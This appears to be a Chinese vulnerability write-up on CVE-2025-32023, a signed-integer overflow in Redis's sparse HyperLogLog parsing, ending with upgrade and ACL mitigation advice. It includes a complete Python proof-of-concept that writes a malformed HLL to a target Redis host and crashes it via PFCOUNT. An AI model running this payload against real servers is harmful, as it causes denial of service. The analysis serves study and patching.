# 漏洞简介
Redis在处理稀疏编码（Sparse Encoding）的HyperLogLog数据结构时，存在一个整数溢出问题，攻击者通过构造溢出可以造成Redis服务崩溃甚至实现RCE。  

# 漏洞原理
HyperLogLog是Redis中用于基数统计的一种数据结构，为了节省内存，它有两种存储方式：密集(Dense)和稀疏(Sparse)，本次漏洞出在稀疏编码的解析逻辑上。    
1. 正常的解析过程  
稀疏编码通过XZERO这种操作码来记录一连串连续的零值，它的解析逻辑类似一个循环，每解析一个操作码，就在一个叫做i的计数器上累加运行长度（Run Length），可以把这个过程理解为一个指针在逐个移动，i就是它当前的位置。  

2. 漏洞如何触发：构造溢出  
构造了一个畸形的HyperLogLog，拼命地往数据里塞入了大量的XZERO操作码，每个XZERO操作码都代表HLL稀疏编码所允许的最大长度为0x4000的连续零值，当一个32位有符号整数i累加的值超过 2,147,483,647 (即32位有符号整数的最大值)后，就会发生整数溢出，i突然变成一个负数**，比如 -0x80000000 (这是最小的负数)。  

3. 后果：危险的“负偏移”  
这个负数i可以被用来做两件危险的事：  
（1）栈溢出写 (max[i] = regval)：当解析VAL操作码时会执行max[i] = regval。如果i是负数，就意味着向max数组的前面（更低的内存地址）写入数据，这会造成栈溢出，通过精心布局，可以覆盖栈上的返回地址，从而控制程序执行流程。  
（2）堆溢出写 (hllDenseSetRegister)：另一个危险在于更新密集(dense)寄存器的宏HLL_DENSE_SET_REGISTER，它用来定位要修改的字节，利用负数i可以计算出指向当前对象之外的内存地址，实现堆溢出，破坏内存中其他关键结构。  

# 搭建靶场
## 在虚拟机安装Redis 8.0.0
# 漏洞复现
小弟技能不足，本次仅能复现Redis服务崩溃场景，请各位大佬见谅。  

POC来源：https://www.exploit-db.com/exploits/52477  

部分代码如下：  
`
import redis
import sys

# --- Configuration ---
REDIS_HOST = '192.168.101.102'
REDIS_PORT = 6379
REDIS_KEY = 'hll:exp'

# HLL encoding type (1 = sparse)
HLL_SPARSE = 1


def p8(value):
    """Convert integer to single byte."""
    return bytes([value])


def xzero(size):
    """
    Construct an 'xzero' run for sparse HLL:
    Creates a run-length encoding entry of zeroes with a specific size.
    """
    if not (1 <= size <= 0x4000):
        raise ValueError("Invalid xzero size: must be between 1 and 0x4000")
    size -= 1
    return p8(0b01_000000 | (size >> 8)) + p8(size & 0xff)


def build_malformed_hll():
    """
    Construct a malformed HLL payload that overflows internal counters.
    """
    payload = b'HYLL'                # Magic header
    payload += p8(HLL_SPARSE)        # Encoding type: sparse
    payload += p8(0) * 3             # Reserved
    payload += p8(0) * 8             # Unused (padding)
    
    assert len(payload) == 0x10      # Check header size
    
    # Append enough xzero runs to cause overflow
    payload += xzero(0x4000) * 0x20000  # == -0x80000000 when cast to signed int

    # Add one more run to complete the structure
    payload += p8(0b11111111)  # Runlen=4, regval=0x20 (but malformed)

    return payload


def main():
    try:
        print(f"[*] Connecting to Redis at {REDIS_HOST}:{REDIS_PORT}...")
        r = redis.Redis(REDIS_HOST, REDIS_PORT)

        print("[*] Building malformed HyperLogLog payload...")
        hll_payload = build_malformed_hll()

        print(f"[*] Writing malformed HLL to key: {REDIS_KEY}")
        r.set(REDIS_KEY, hll_payload)

        print("[*] Triggering HLL merge operation (pfcount)...")
        r.pfcount(REDIS_KEY, REDIS_KEY)

        print("[+] Exploit triggered successfully.")
    except Exception as e:
        print(f"[!] Exploit failed: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()
`

备注：如果Redis开启了认证，上面的脚本会执行失败，需要将REDIS_PASSWORD = 'your_password'添加到r = redis.Redis(...)的连接参数中。  

生产环境中即使仅触发崩溃也会造成拒绝服务攻击。  

# 漏洞加固
CVE-2025-32023属于高危漏洞但利用难度很高，真正实现RCE需要深入理解Redis源码中HLL稀疏编码的解析逻辑、Redis的内存管理机制、目标系统的ASLR/PIE等保护机制。  
推荐将Redis升级到官方发布的修复版本：  
8.0.3 或更高版本  
7.4.5 或更高版本  
7.2.10 或更高版本  
6.2.19 或更高版本  
如果不能立刻升级，可以通过Redis的ACL功能，禁止普通用户执行受影响的HLL命令：  
PFADD  
PFCOUNT  
PFMERGE  